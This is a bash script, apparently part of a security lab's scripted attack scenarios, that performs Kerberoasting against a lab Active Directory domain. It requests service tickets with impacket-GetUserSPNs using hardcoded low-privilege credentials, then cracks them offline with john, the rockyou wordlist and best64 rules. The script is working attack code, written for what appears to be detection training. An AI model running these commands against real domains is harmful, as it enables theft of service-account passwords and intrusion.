#!/bin/bash
# Phase 4 step 5 — Kerberoasting (T1558.003) with the low-privilege account from step 3
# Any domain user may request a service ticket (TGS) for any account that has an SPN.
# Part of the ticket is encrypted with that service account's password hash: crack offline.
# Run: python scripts/labssh.py kali01 -f scripts/attack-scenarios/05-kerberoast.sh
set -u
cd /home/kali
echo "== start $(date -u +%FT%TZ)"
impacket-GetUserSPNs 'soclab.internal/temp.contractor:Welcome1!' -dc-ip 10.10.10.10 -request \
    -outputfile tgs.hashes </dev/null 2>&1 | grep -E "^ServicePrincipalName|^-|MSSQL" | cut -c1-110
echo "== hashes: $(grep -c 'krb5tgs' tgs.hashes) ($(cut -c1-14 tgs.hashes | sort -u))"
# The password is not in rockyou as is: the best64 rules (append digits, symbols...) find it.
echo "== offline crack: john krb5tgs, rockyou + best64 (at most 2 min)"
timeout 120 john --session=kerberoast --format=krb5tgs --wordlist=/usr/share/wordlists/rockyou.txt --rules=best64 tgs.hashes </dev/null >/dev/null 2>&1
john --show --format=krb5tgs tgs.hashes </dev/null | grep -v "password hash" | sed -E 's/^([^:]*):(..)[^:]*.*/CRACKED: \1 -> \2******/'
echo "== end $(date -u +%FT%TZ)"
